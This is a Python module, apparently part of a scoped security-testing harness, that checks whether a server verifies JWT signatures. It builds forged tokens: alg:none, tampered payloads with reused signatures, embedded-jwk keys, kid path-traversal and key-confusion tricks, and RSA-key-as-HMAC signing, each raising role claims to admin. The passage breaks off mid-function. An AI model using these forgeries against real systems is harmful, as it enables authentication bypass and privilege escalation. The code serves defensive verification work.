"""
JWT forgery confirmation leg (deterministic, pure Python -- no host tool).

The jwt agent can only GUESS that a hand-rolled JWT verifier is weak. This proves
it: take the real token the request carried, mint FORGED variants, replay the same
request as each, and compare against a garbage-signature token. If a forged token
is accepted where garbage is rejected, the server is not verifying the signature --
a confirmed authentication bypass / privilege escalation.

Three forgeries, all classic hand-rolled-verifier bugs:
  - alg:none  -- header alg set to "none", signature stripped. A verifier that
                honours "none" accepts an unsigned token.
  - payload tamper, original signature kept -- claims changed but the ORIGINAL
                signature reused. A verifier that never actually checks the
                signature (or checks the wrong bytes) accepts it.
  - embedded key (CVE-2018-0114) -- a token signed with a key pair of our own, whose
                public half travels in the header (`jwk`). A verifier that takes the
                key from the token accepts it. Sent for RS/PS/ES tokens only.
Each forgery ALSO escalates role-shaped claims (role->admin, is_admin->true, ...),
so acceptance is not just a bypass but a privilege gain.

Confirmation requires a CONTROL: a garbage-signature token must be REJECTED. That
rules out "the endpoint ignores auth entirely" (which the access-control legs
cover) -- here we specifically prove the signature check is broken.

A route whose tokenless answer already equals the authenticated one (a public
route) is skipped after two requests: the token does not gate access there, so no
forged or invalid-signature token can show a signature bug.

With validators.jwt_forge.key_sources (off by default) a token that names where its key
comes from (jku, x5u, kid) is tried last: jwt_key_sources.py.

GET-only and scope-gated, like the other replay legs. Deterministic; no LLM.
"""
from __future__ import annotations
from harness import scope_lock

import base64
import functools
import hashlib
import hmac
import json
import re
import secrets
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import urlsplit

import httpx

from harness.access_shown import access_shown, mask_volatile, refusal
from harness import global_throttle, identity_compare
import harness.missing_auth_probe as map_
from harness.control_outcome import CONTROL_HELD
from harness.intermediary_block import throttled
from harness.models import Finding, HttpExchange
from harness.run_observations import public_keys_in
from . import effects as fx
from . import jwt_weak_secret
from .routing import LabelRule
from .base import SentAnswer, Validator, ValidationResult
from .random_order import READ_REPEATS, follows
from .readiness import Refusal

_JWT_RE = re.compile(r"\b(eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]*)\b")
# Claims that, when present, we flip to an elevated value -- so a confirmed forge
# is a privilege escalation, not just a re-sign of the same identity.
_ROLE_CLAIMS = {"role": "admin", "roles": ["admin"], "is_admin": True, "admin": True,
                "isadmin": True, "user_role": "admin", "scope": "admin", "authz": "admin",
                "privilege": "admin", "group": "admin", "sub": "administrator",
                "username": "administrator", "user": "administrator"}


# "Materially the same" for the tokenless-first skip: lengths within this fraction,
# and no comparison at all on bodies larger than the cap (the full flow runs).
_SAME_LENGTH_TOLERANCE = 0.02
_SAME_MAX_CHARS = 50_000
# Before that skip, one forged alg:none token with escalated role claims: a route
# that serves anonymous callers can still show more to a forged admin identity
# (optional auth that rejects bad tokens). Off only in a negative-control test.
_FORGED_PROBE_BEFORE_SKIP = True


def _answers_materially_same(a, b) -> bool:
    """True when two (status, body) answers are the same answer: the same status
    class and the same body after whitespace normalisation, or bodies within 2% in
    length that also pass the repo's trigram match (per-request noise such as a
    timestamp or nonce). Equal length alone is not enough: a public view and a
    private one of similar size must stay different, or the skip would hide a bug."""
    (a_status, a_body), (b_status, b_body) = a, b
    if a_status is None or b_status is None or a_status // 100 != b_status // 100:
        return False
    a_norm, b_norm = " ".join((a_body or "").split()), " ".join((b_body or "").split())
    if a_norm == b_norm:
        return True
    longest = max(len(a_norm), len(b_norm))
    if longest > _SAME_MAX_CHARS or abs(len(a_norm) - len(b_norm)) > _SAME_LENGTH_TOLERANCE * longest:
        return False
    return identity_compare.similarity(a_norm, b_norm) >= identity_compare.MATCH_THRESHOLD


def _b64url_decode(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def _b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode("ascii")


def _extract_jwt(headers: dict) -> tuple[str, str] | None:
    """(header_name, token) for the first JWT found in Authorization or Cookie."""
    for k, v in (headers or {}).items():
        m = _JWT_RE.search(v or "")
        if m:
            return k, m.group(1)
    return None


def _decode(token: str):
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
    except (ValueError, json.JSONDecodeError):
        return None
    if not isinstance(header, dict) or not isinstance(payload, dict):
        return None
    return header, payload, parts[2]


def _escalate(payload: dict) -> dict:
    p = dict(payload)
    for claim, elevated in _ROLE_CLAIMS.items():
        if claim in p:
            p[claim] = elevated
    # A forgery probe must never silently replay the original valid token.  Some
    # JWTs carry none of the common identity/role claim names above; add a benign
    # synthetic claim so the signed bytes still change and signature reuse is a
    # real negative control rather than a false confirmation.
    if p == payload:
        p["harness_probe"] = "signature-must-change"
    return p


def _forge_alg_none(header: dict, payload: dict) -> str:
    h = dict(header); h["alg"] = "none"
    return (_b64url_encode(json.dumps(h, separators=(",", ":")).encode())
            + "." + _b64url_encode(json.dumps(_escalate(payload), separators=(",", ":")).encode()) + ".")


def _forge_keep_sig(header: dict, payload: dict, sig: str) -> str:
    return (_b64url_encode(json.dumps(header, separators=(",", ":")).encode())
            + "." + _b64url_encode(json.dumps(_escalate(payload), separators=(",", ":")).encode())
            + "." + sig)


def _hs256(header: dict, payload: dict, key: bytes) -> str:
    """A validly HS256-signed token over the (escalated) payload with `key`."""
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(_escalate(payload), separators=(",", ":")).encode())
    sig = hmac.new(key, f"{h}.{p}".encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{_b64url_encode(sig)}"


def _rsa_jwks_to_pem(body: str, kid: str | None = None) -> list[tuple[str, bytes]]:
    """Convert public RSA JWKs to the PEM bytes vulnerable verifiers misuse as HMAC keys."""
    try:
        document = json.loads(body or "")
    except (TypeError, ValueError, json.JSONDecodeError):
        return []
    keys = document.get("keys", []) if isinstance(document, dict) else []
    out: list[tuple[str, bytes]] = []
    try:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicNumbers
    except ImportError:
        return []
    for item in keys:
        if not isinstance(item, dict) or item.get("kty") != "RSA":
            continue
        item_kid = str(item.get("kid") or "")
        if kid and item_kid and item_kid != kid:
            continue
        try:
            n = int.from_bytes(_b64url_decode(str(item["n"])), "big")
            e = int.from_bytes(_b64url_decode(str(item["e"])), "big")
            pem = RSAPublicNumbers(e, n).public_key().public_bytes(
                serialization.Encoding.PEM,
                serialization.PublicFormat.SubjectPublicKeyInfo)
        except (KeyError, TypeError, ValueError):
            continue
        out.append((item_kid, pem))
    return out


# Public keys the run already holds (its observed answers, the engagement's
# captures, the handed exchange): how many keys, the HMAC-secret byte strings
# tried per key, and the captures scanned. Bounds the extra forged sends.
_MAX_CAPTURED_KEYS = 4
_MAX_CAPTURED_KEY_FORGERIES = 8
_MAX_CAPTURES_SCANNED = 2000


def _pem_hmac_secrets(block: str) -> list[bytes]:
    """The byte strings a confused verifier may use as its HMAC secret for one
    served RSA public-key PEM: the block exactly as served, with and without a
    final newline, and its SubjectPublicKeyInfo and PKCS#1 PEM serialisations.
    [] for a block that is not an RSA public key."""
    try:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicKey
        key = serialization.load_pem_public_key(block.replace("\r\n", "\n").encode())
    except Exception:  # boundary: ImportError, a malformed block, an unsupported key: no key
        return []
    if not isinstance(key, RSAPublicKey):
        return []
    text = block.replace("\r\n", "\n").rstrip("\n")
    out: list[bytes] = []
    served_eol = "\r\n" if "\r\n" in block else "\n"
    for candidate in (block.encode(), (block + served_eol).encode(), (text + "\n").encode(),
                      text.encode(),
                      key.public_bytes(serialization.Encoding.PEM,
                                       serialization.PublicFormat.SubjectPublicKeyInfo),
                      key.public_bytes(serialization.Encoding.PEM,
                                       serialization.PublicFormat.PKCS1)):
        if candidate not in out:
            out.append(candidate)
    return out


def _captured_key_secrets(keys, kid: str | None) -> list[tuple[str, bytes]]:
    """(key kid, HMAC secret) for each captured public key: a PEM's byte forms,
    an RSA JWK's PEM (a JWK whose kid differs from the token's is skipped)."""
    out: list[tuple[str, bytes]] = []
    for kind, key_kid, material in keys:
        if kind == "pem":
            out += [("", secret) for secret in _pem_hmac_secrets(material)]
        elif kind == "jwk":
            out += _rsa_jwks_to_pem(json.dumps({"keys": [json.loads(material)]}), kid)
    return out


def _kid_forgeries(header: dict, payload: dict) -> list[tuple[str, str]]:
    """`kid` key-confusion variants (V9). When a verifier derives the HMAC key
    from the attacker-controlled `kid` header, the key is known, so a validly
    HS256-signed forgery is accepted:
      - kid used DIRECTLY as the key: kid=S, key=S (the naive impl).
      - kid -> a file that reads empty / fails to read, and the impl falls back to
        an EMPTY key: kid=/dev/null|nonexistent, key=b"".
    All are properly HS256-signed with the key the kid implies, so they pass a
    real signature check under the confused key -- distinct from alg:none."""
    out: list[tuple[str, str]] = []
    sentinel = "harnesskid" + secrets.token_hex(3)
    h_direct = {**header, "alg": "HS256", "kid": sentinel}
    out.append((f"kid used as HMAC key (kid={sentinel!r})", _hs256(h_direct, payload, sentinel.encode())))
    for kid in ("../../../../../../../../dev/null", "/dev/null", f"/nonexistent-{secrets.token_hex(3)}"):
        h_empty = {**header, "alg": "HS256", "kid": kid}
        out.append((f"kid->empty/unreadable file, empty-key fallback (kid={kid!r})",
                    _hs256(h_empty, payload, b"")))
    return out


@functools.lru_cache(maxsize=1)
def _own_rsa_key():
    """The key pair the embedded-key forgeries are signed with, made once per process;
    None without the cryptography package."""
    try:
        from cryptography.hazmat.primitives.asymmetric import rsa
    except ImportError:
        return None
    return rsa.generate_private_key(public_exponent=65537, key_size=2048)


# Header members that name a verification key; the forgery names only its own.
_KEY_MEMBERS = frozenset({"jwk", "jku", "x5c", "x5u", "x5t", "x5t#s256"})
EMBEDDED_JWK = "attacker key embedded in the token's jwk header"


def _embedded_jwk_forgeries(header: dict, payload: dict) -> list[tuple[str, str]]:
    """RS256 tokens signed with our own key, its public half in the `jwk` header: with
    elevated claims, then with the captured claims plus one (a server may look the
    elevated name up and find nobody)."""
    key = _own_rsa_key()
    if key is None or not str(header.get("alg") or "").upper().startswith(("RS", "PS", "ES")):
        return []
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.asymmetric import padding
    public = key.public_key().public_numbers()

    def number(n: int) -> str:
        return _b64url_encode(n.to_bytes((n.bit_length() + 7) // 8, "big"))
    kid = str(header.get("kid") or "harness-" + secrets.token_hex(3))
    head = {**{k: v for k, v in header.items() if k.lower() not in _KEY_MEMBERS}, "alg": "RS256", "kid": kid,
            "jwk": {"kty": "RSA", "use": "sig", "alg": "RS256", "kid": kid,
                    "n": number(public.n), "e": number(public.e)}}
    out = []
    for claims in (_escalate(payload), {**payload, "harness_probe": "embedded_jwk"}):
        signed = ".".join(_b64url_encode(json.dumps(part, separators=(",", ":")).encode())
                          for part in (head, claims))
        sig = key.sign(signed.encode(), padding.PKCS1v15(), hashes.SHA256())
        out.append((EMBEDDED_JWK, f"{signed}.{_b64url_encode(sig)}"))
    return out


WEAK_SECRET = "HMAC secret recovered offline"

# The canonical classes a forged JWT's acceptance proves -- the token
# itself, and the authentication it stands for (broken_authentication -> auth).
_JWT_CLAIM_CLASSES = frozenset({"jwt", "auth"})


def token_accepted(status: int | None, body: str) -> bool:
    """True when a probe's answer is a real payload: the acceptance rule of this
    validator's probes (missing_auth_probe._substantive), and not a refusal sent with
    a 200. Status -1 = no answer."""
    return status is not None and status >= 0 and map_._substantive(status, body) and not refusal(status, body)


def judge_forged_token(variant: str, original_status: int, original_body_length: int,
                       forged: tuple[int | None, str], forged_body_length: int,
                       no_token: tuple[int | None, str] | None) -> tuple[str, float, str]:
    """(outcome, confidence, summary) for one forged token sent with no other
    credential (the Burp plane's probes; plane_observations judges them).
    outcome: confirmed | supported | rejected | inconclusive. Pure.

    Accepted means a real payload (missing_auth_probe._substantive: 2xx, a
    non-empty body, not a login page), as for this validator's own probes. A
    forged token proves a signature bypass only on a token-gated resource: the
    no-token control must have been refused cleanly (3xx/4xx, or a 2xx login
    page or empty body); a 5xx is no clean refusal. Ported from the Burp plane's
    former JwtForgeryLogic.evaluate: confirmation also needs the forged answer
    to match the original's status and body length (within max(20, 10%))."""
    f_status = forged[0]
    if not token_accepted(*forged):
        return ("rejected", 0.8, f"The forged token ({variant}) was refused (status {f_status}): signature "
                                 "verification appears to be enforced for this bypass attempt.")
    if no_token is None or no_token[0] is None or no_token[0] < 0:
        return ("inconclusive", 0.0, f"A forged token ({variant}) was accepted, but the no-token control got "
                                     "no response, so this cannot be told apart from a public resource; "
                                     "not a negative result.")
    n_status = no_token[0]
    if token_accepted(*no_token):
        return ("rejected", 0.7, f"The resource also answers with no token at all (status {n_status}): it is "
                                 f"not token-gated, so the forged token ({variant}) being accepted says nothing "
                                 "about signature verification.")
    if not 200 <= n_status < 500:
        return ("supported", 0.5, f"A forged token ({variant}) was accepted, but the no-token control returned "
                                  f"{n_status}, which is not a clean authentication refusal: worth a manual "
                                  "check rather than treating this as confirmed.")
    similar = (original_body_length > 0 and
               abs(original_body_length - forged_body_length) < max(20, original_body_length // 10))
    if f_status == original_status and similar:
        return ("confirmed", 0.9, f"JWT signature not verified: a forged token ({variant}) was accepted with "
                                  f"the original's status ({f_status}) and a similarly-shaped body, while the "
                                  f"same request with no token was refused (status {n_status}).")
    return ("supported", 0.55, f"A forged token ({variant}) was accepted on a token-gated resource, but the "
                               "response differs enough from the original that this may be a different code "
                               "path: worth a manual comparison rather than treating this as confirmed.")


@dataclass
class _JwtCase:
    """One validation's captured token, decoded, and the answers the later steps reuse."""
    exchange: HttpExchange
    hdr_name: str
    token: str
    header: dict
    payload: dict
    sig: str
    probes: int = 0
    weak_key: bytes | None = None  # a listed HMAC secret that verifies the token (offline)
    n_sent: Any = None  # the tokenless request's answer
    r_sent: Any = None  # the captured token's replay, kept as the proof baseline
    g_sent: Any = None  # the garbage-signature control's answer

    def headers_with(self, tok: str) -> dict:
        """The captured headers with `tok` in place of the JWT."""
        request_headers = self.exchange.request_headers or {}
        h = {k: v for k, v in request_headers.items() if k.lower() != self.hdr_name.lower()}
        orig = request_headers.get(self.hdr_name, "")
        h[self.hdr_name] = _JWT_RE.sub(tok, orig) if _JWT_RE.search(orig) else f"Bearer {tok}"
        return h

    def headers_without_token(self) -> dict:
        """The unauthenticated baseline: drop the JWT-bearing header entirely."""
        return {k: v for k, v in (self.exchange.request_headers or {}).items()
                if k.lower() != self.hdr_name.lower()}


@dataclass
class _ForgeryPlan:
    """The forged tokens to send, and the JWKS fetches made (and missed) building them."""
    forgeries: list[tuple[str, str]]
    misses: list[str] = field(default_factory=list)
    jwks_probes: int = 0
    captured_key_forgeries: int = 0


class JwtForgeValidator(Validator):
    name = "jwt_forge"

    @classmethod
    def readiness(cls, q):
        if q.method != "GET":
            return Refusal("unsupported", "unsupported_method", "JWT forge replay is GET-only")
        token = _extract_jwt(q.exchange.request_headers)
        if not token:
            return Refusal("needs_prerequisite", "missing_jwt", "an observed JWT is required")
        if not _decode(token[1]):
            return Refusal("needs_prerequisite", "undecodable_jwt",
                           "a complete decodable observed JWT is required")
        return None
    # Engagement-path labels this leg confirms (validators/routing.py).
    engagement_labels = LabelRule(phrases=("jwt", "algorithm confusion", "algorithm_confusion"))
    # A forged token's acceptance, filed apart from a finding of another
    # class, is a jwt finding (not "auth", the first of finding_classes' canonicals).
    mechanism_class = "jwt"
    finding_classes = {"jwt", "algorithm_confusion", "jwt_algorithm_confusion",
                       "authentication_bypass", "broken_authentication", "weak_token"}
    active = True
    effects = frozenset({fx.READS, fx.USES_CREDENTIALS})
    resend_after_park = True   # VG-9: read-only (effects within reads/uses_credentials)

    def __init__(self, *, allowed_hosts: list[str] | None = None, timeout: float = 10.0,
                 run_context=None, key_sources=None):
        self.allowed_hosts = allowed_hosts or []
        self.timeout = timeout
        self.run_context = run_context
        self.key_sources = key_sources   # jwt_key_sources.KeySources, None when the switch is off
        if key_sources is not None:
            # The target then calls back to our listener: no longer a read-only check, so not
            # one the oracle re-runs or VG-9 resends.
            self.effects = self.effects | {fx.OUT_OF_BAND}
            self.resend_after_park = False
            self.oob_callbacks_enabled = key_sources.oob_callbacks_enabled

    def applies(self, finding: Finding, exchange: HttpExchange) -> bool:
        # Fire on a jwt-ish finding OR whenever the request actually carries a JWT
        # (an agent may mislabel the class but the token is right there to test).
        low = (finding.vulnerability_class or "").lower()
        jwtish = super().applies(finding, exchange) or "jwt" in low or "token" in low or "algorithm" in low
        return jwtish and _extract_jwt(exchange.request_headers or {}) is not None

    def claims_class(self, finding: Finding, exchange: HttpExchange | None = None) -> bool:
        """The class half of applies(), without the JWT-present shape. A
        finding whose class (categories.finding_class, the reading issues group
        on) is another canonical class is never a JWT forgery's to confirm -- a
        reset token or a CSRF token is not a JWT, even
        though finding_classes' "weak_token" canonicalises to reset_token and so
        still routes such a finding here (applies() is unchanged; the leg runs)."""
        from harness.categories import CANONICAL_CATEGORIES, finding_class
        low = (finding.vulnerability_class or "").lower()
        cls = finding_class(low)
        if cls in CANONICAL_CATEGORIES and cls not in _JWT_CLAIM_CLASSES:
            return False
        return (Validator.applies(self, finding, exchange)
                or "jwt" in low or "algorithm" in low or "token" in low)

    def _skip(self, why: str) -> ValidationResult:
        return ValidationResult(self.name, "skipped", "jwt", summary=why)

    def _captured_public_keys(self, exchange: HttpExchange) -> list[tuple[str, str, str]]:
        """(kind, kid, material) for the public keys the run already holds in scope:
        the handed exchange's own answer, the run's observed answers
        (RunContext.observations) and the engagement's captures. Nothing is fetched."""
        found: list[tuple[str, str, str]] = []

        def in_scope(url: str) -> bool:
            return bool(url) and (not self.allowed_hosts
                                  or scope_lock.host_in_scope(url, self.allowed_hosts))

        def add(kind: str, kid: str, material: str) -> None:
            if len(found) < _MAX_CAPTURED_KEYS and not any(f[0] == kind and f[2] == material
                                                          for f in found):
                found.append((kind, kid, material))

        def scan(url: str, status, body) -> None:
            if in_scope(url) and isinstance(body, str) and isinstance(status, int) \
                    and 200 <= status < 300:
                for kind, kid, material in public_keys_in(body):
                    add(kind, kid, material)

        scan(exchange.url, exchange.response_status, exchange.response_body)
        run = self.run_context
        observations = getattr(run, "observations", None)
        if observations is not None:
            try:
                for url, kind, kid, material in observations.public_keys():
                    if in_scope(url):
                        add(kind, kid, material)
            except Exception:  # boundary: observed keys are optional extra material
                pass
        context = getattr(run, "experiment_context", None)
        captured = (context.get("captured") if isinstance(context, dict) else None) or ()
        for item in list(captured)[:_MAX_CAPTURES_SCANNED]:
            if len(found) >= _MAX_CAPTURED_KEYS:
                break
            if isinstance(item, dict):
                scan(str(item.get("url") or ""), item.get("response_status"), item.get("response_body"))
            else:
                scan(str(getattr(item, "url", "") or ""), getattr(item, "response_status", None),
                     getattr(item, "response_body", None))
        return found

    async def _probe(self, url: str, headers: dict) -> tuple[int | None, str]:
        """(status, body), or (None, why) when the probe got no response: the
        refusal outcome or the transport exception class."""
        try:
            # Only through the run (Validator's no-run guard).
            from harness.run_context import ScopePolicy, TypedRequest
            credential_headers = {k: v for k, v in headers.items()
                                  if k.lower() in ("authorization", "cookie", "proxy-authorization")}
            session_ref = "jwt-forge:" + hashlib.sha256(
                repr(sorted(credential_headers.items())).encode()).hexdigest()[:16]
            # A forged token is this check's own credential, never one of the
            # run's identities (r9: cross_identity replayed every later IDOR
            # check as each forged token: about 7k sends, every one answered 401).
            self.run_context.sessions.register(
                session_ref, session_ref, credential_headers,
                allowed_origins=[ScopePolicy.origin_of(url)], role="negative-control",
                ephemeral=True)
            request_headers = {k: v for k, v in headers.items()
                               if k.lower() not in ("authorization", "cookie", "proxy-authorization")}
            outcome = await self.run_context.executor().execute(
                TypedRequest("GET", url, headers=request_headers),
                capability=self.name, session_ref=session_ref)
            if not outcome.executed:
                return None, f"refused by the run ({outcome.outcome})"
            if not outcome.ok:
                art = getattr(outcome, "artifact", None)
                return None, getattr(art, "transport_outcome", "") or outcome.error
            return SentAnswer((outcome.status, outcome.body or ""), outcome.artifact_id)
        except httpx.HTTPError as e:
            return None, e.__class__.__name__

    async def validate(self, finding: Finding, exchange: HttpExchange) -> ValidationResult:
        case = self._jwt_case(exchange)
        if isinstance(case, ValidationResult):
            return case
        skipped = await self._jwt_step_discriminator(case)
        if skipped is not None:
            return skipped
        decided = await self._jwt_step_garbage_control(case)
        if decided is not None:
            return decided
        plan = await self._jwt_step_forgeries(case)
        result = await self._jwt_step_verdict(case, plan)
        if self.key_sources is None or result.confirmed:
            return result
        examined = await self.key_sources.examine(self, case, result)
        return self._jwt_counted(case, examined) if examined.confirmed else examined

    def _jwt_case(self, exchange: HttpExchange) -> _JwtCase | ValidationResult:
        """The decoded token this exchange carries, or the skip that says why there is none."""
        if (exchange.method or "GET").upper() != "GET":
            return self._skip("jwt-forge replay is GET-only (safe)")
        host = urlsplit(exchange.url).hostname or ""
        if self.allowed_hosts and not scope_lock.host_in_scope(exchange.url, self.allowed_hosts):
            return self._skip(f"host {host!r} out of scope")
        found = _extract_jwt(exchange.request_headers or {})
        if not found:
            return self._skip("no JWT in the request to forge")
        hdr_name, token = found
        decoded = _decode(token)
        if not decoded:
            return self._skip("token is not a decodable JWT")
        header, payload, sig = decoded
        # Offline: a listed HMAC secret that verifies the captured token IS its key.
        return _JwtCase(exchange, hdr_name, token, header, payload, sig,
                        weak_key=jwt_weak_secret.recover(token, exchange.url))

    async def _jwt_send(self, case: _JwtCase, url: str, headers: dict):
        """Every probe goes through here so the verdict can record how many were sent."""
        case.probes += 1
        return await self._probe(url, headers)

    async def follows_token(self, case: _JwtCase, attack: dict, controls: list[dict], granted) -> bool | None:
        """Whether access follows the token: the headers `attack` get it and the `controls`
        (by turns) do not, every time, in a random order. A page that refuses now and then
        whoever asks fails this. None: one got no answer."""
        turn = 0

        async def asks(headers: dict, wanted: bool) -> bool | None:
            sent = await self._jwt_send(case, case.exchange.url, headers)
            if sent[0] is None or throttled(sent[0]):
                return None
            return (token_accepted(*sent) and bool(await granted(sent))) is wanted

        async def control() -> bool | None:
            nonlocal turn
            turn += 1
            return await asks(controls[turn % len(controls)], False)
        return await follows(lambda: asks(attack, True), control)

    async def _jwt_settled(self, case: _JwtCase, result: ValidationResult, attack: dict, control: dict,
                           granted) -> ValidationResult:
        """A result about to be confirmed: as it is when access follows the token, else inconclusive."""
        repeats = await self.follows_token(case, attack, [control], granted)
        if repeats:
            result.evidence += (f" Both were sent {READ_REPEATS} times more in a random order, and every answer was "
                                f"the same.")
            return self._jwt_counted(case, result)
        why = ("this page grants and refuses the same request by turns or by chance" if repeats is False else
               "a request of the closing repeats got no answer")
        return self._jwt_counted(case, ValidationResult(
            self.name, "inconclusive", "jwt", confidence=0.0,
            summary=f"JWT check undecided: a token that should be refused was accepted once, but not every time: {why}; "
                    f"not a negative result",
            evidence=f"Repeated at {case.exchange.url} in a random order against its control."))

    def _jwt_counted(self, case: _JwtCase, result: ValidationResult) -> ValidationResult:
        """The result with the probe count appended, and a confirmed one's verification-policy fingerprint."""
        note = f"probes sent: {case.probes}"
        result.evidence = f"{result.evidence} [{note}]" if result.evidence else note
        if result.confirmed:
            # Batch 08: the verification policy this token is judged under (algorithm,
            # key id, issuer, audience), so equivalent routes group as one issue and a
            # token from another issuer or key never merges with it.
            from harness.validators.base import header_fingerprint
            header, payload = case.header, case.payload
            result.header_fingerprint = header_fingerprint(
                "jwt", header.get("alg"), header.get("kid"), header.get("typ"),
                payload.get("iss"), json.dumps(payload.get("aud"), sort_keys=True))
        return result

    async def _jwt_baseline(self, case: _JwtCase):
        """The captured token itself, replayed: the authenticated answer a
        confirming exchange is audited against (Ticket 6 proof baseline).
        Reuses the tokenless-first replay when one answered; named only when
        it was still accepted; outside a run it names nothing."""
        if self.run_context is None:
            return None
        sent = await self._jwt_replay(case)
        return sent if token_accepted(*sent) else None

    async def _jwt_replay(self, case: _JwtCase):
        """The captured token's own answer now, sent once per check."""
        if case.r_sent is None or case.r_sent[0] is None:
            case.r_sent = await self._jwt_send(case, case.exchange.url, case.headers_with(case.token))
        return case.r_sent

    async def _jwt_step_discriminator(self, case: _JwtCase) -> ValidationResult | None:
        """CHEAP DISCRIMINATOR FIRST: one tokenless request. When it already gets a
        real payload, the captured token is replayed once; the same answer for
        both means the token does not gate this route, so neither a forged nor an
        invalid-signature token can show a signature bug -- stop before the probes."""
        url = case.exchange.url
        n_sent = case.n_sent = await self._jwt_send(case, url, case.headers_without_token())
        if not map_._substantive(*n_sent):
            return None
        r_sent = case.r_sent = await self._jwt_send(case, url, case.headers_with(case.token))
        if not (r_sent[0] is not None and map_._substantive(*r_sent)
                and _answers_materially_same(n_sent, r_sent)):
            return None
        a_sent = (await self._jwt_send(case, url, case.headers_with(
                      _forge_alg_none(case.header, case.payload)))
                  if _FORGED_PROBE_BEFORE_SKIP else None)
        # A rejected or identical forged answer keeps the skip; only a forged
        # token that gets a DIFFERENT real answer sends the route through the
        # full flow below, where the forgery leg can confirm it.
        if a_sent is None or not map_._substantive(*a_sent) \
                or _answers_materially_same(a_sent, r_sent):
            return self._jwt_counted(case, self._skip(
                "token does not gate this route: a tokenless request returns the same "
                "answer as the authenticated one, and a forged admin token changes "
                "nothing; a signature check cannot change access here"
                + (". The token's HMAC secret IS guessable (recovered offline); check "
                   "it on a route the token gates" if case.weak_key is not None else "")))
        return None

    @staticmethod
    def _garbage(case: _JwtCase) -> str:
        return f"{case.token.rsplit('.', 1)[0]}.{_b64url_encode(b'not-a-valid-signature-xxxx')}"

    async def _jwt_step_garbage_control(self, case: _JwtCase) -> ValidationResult | None:
        """CONTROL: a garbage-signature token must be rejected, else the endpoint
        isn't verifying anything and "forged accepted" would be meaningless."""
        g_sent = case.g_sent = await self._jwt_send(case, case.exchange.url, case.headers_with(self._garbage(case)))
        g_status, g_body = g_sent
        if g_status is None:
            return self._jwt_counted(case, ValidationResult(self.name, "error", "jwt", summary=f"garbage-token control probe failed ({g_body or 'no response'})"))
        if throttled(g_status):
            return self._jwt_counted(case, ValidationResult(
                self.name, "inconclusive", "jwt", confidence=0.0,
                summary=f"JWT check incomplete: the garbage-signature control was not answered by the "
                        f"application ({throttled(g_status)}); not a negative result"))
        if token_accepted(g_status, g_body):
            return await self._jwt_garbage_accepted(case)
        return None

    async def _jwt_garbage_accepted(self, case: _JwtCase) -> ValidationResult | None:
        """The endpoint answers an INVALID-signature token with a real payload. None
        when that payload is not what the captured token gets (a refusal sent with a
        200): the forgeries are then judged against it. Otherwise it is EITHER the
        unverified-signature bug (the server never checks the signature) OR a
        public endpoint that ignores the token. Disambiguate with the TOKENLESS
        control: if removing the token is DENIED while the invalid-signature
        token is accepted, the token DOES gate access yet its signature is not
        checked -- confirmed, safely (GET only, no forged privileged action).
        The tokenless answer is already in hand; only an unanswered one resends."""
        exchange, g_sent = case.exchange, case.g_sent
        g_status, g_body = g_sent
        if case.n_sent[0] is None:
            case.n_sent = await self._jwt_send(case, exchange.url, case.headers_without_token())
        n_sent = case.n_sent
        n_status, n_body = n_sent
        if n_status is None or throttled(n_status):
            return self._jwt_counted(case, ValidationResult(
                self.name, "inconclusive", "jwt", confidence=0.0,
                summary=f"JWT check incomplete: a garbage-signature token was accepted (HTTP "
                        f"{g_status}) but the tokenless control got no response "
                        f"({throttled(n_status) or n_body or 'no response'}), so an unverified signature cannot be told "
                        f"from an endpoint that ignores the token; not a negative result",
                evidence=f"invalid-signature token -> HTTP {g_status} at {exchange.url}; the "
                         f"same request with no token was never answered."))
        if not token_accepted(n_status, n_body):
            r_sent = await self._jwt_replay(case)
            if r_sent[0] is None or not token_accepted(*r_sent):
                return self._jwt_counted(case, ValidationResult(
                    self.name, "inconclusive", "jwt", confidence=0.0,
                    summary=f"JWT check incomplete: the captured token itself is not accepted now "
                            f"({refusal(*r_sent) if r_sent[0] is not None else r_sent[1] or 'no response'}), so "
                            f"nothing shows what an accepted token gets; not a negative result",
                    evidence=f"invalid-signature token -> HTTP {g_status} at {exchange.url}; the captured token "
                             f"got no granted answer to compare it with."))
            if not access_shown(g_sent, r_sent, [n_sent]):
                return None
            result = ValidationResult(
                self.name, "confirmed", "jwt", confidence=0.9,
                summary="JWT signature not verified: a token with an INVALID signature was accepted "
                        "for authenticated access that a tokenless request is denied -- the server "
                        "does not check the signature (authentication bypass / privilege escalation).",
                evidence=(f"invalid-signature token returned a protected payload (HTTP {g_status}) at "
                          f"{exchange.url}, the same content the captured token gets; the same request with NO token returned a non-authenticated "
                          f"response (login page/redirect, HTTP {n_status}). Because the signature is "
                          f"unchecked, any claim (e.g. an admin identity) can be forged."),
                raw_output=(g_body or "")[:600]).with_artifacts(
                    baseline=await self._jwt_baseline(case), attack=g_sent, controls=[n_sent])

            async def granted(sent) -> bool:
                return bool(access_shown(sent, r_sent, [n_sent]))
            return await self._jwt_settled(case, result, case.headers_with(self._garbage(case)),
                                           case.headers_without_token(), granted)
        if case.r_sent is not None and case.r_sent[0] is not None and token_accepted(*case.r_sent) \
                and not access_shown(g_sent, case.r_sent):
            return None   # neither answer is what the captured token gets
        return self._jwt_counted(case, self._skip(
            "endpoint accepts a garbage-signature token AND a tokenless request -- it "
            "does not gate on the token at all (an access-control leg covers that, not a "
            "signature-verification bug)"))

    async def _jwt_step_forgeries(self, case: _JwtCase) -> _ForgeryPlan:
        """Every forged token to try: alg:none, reused signature, algorithm confusion, kid tricks."""
        header, payload = case.header, case.payload
        # Probes that got no response: a forgery that never answered
        # was not rejected, and a JWKS fetch that never answered leaves the
        # algorithm-confusion forgery unbuilt.
        plan = _ForgeryPlan(forgeries=[
            ("alg:none", _forge_alg_none(header, payload)),
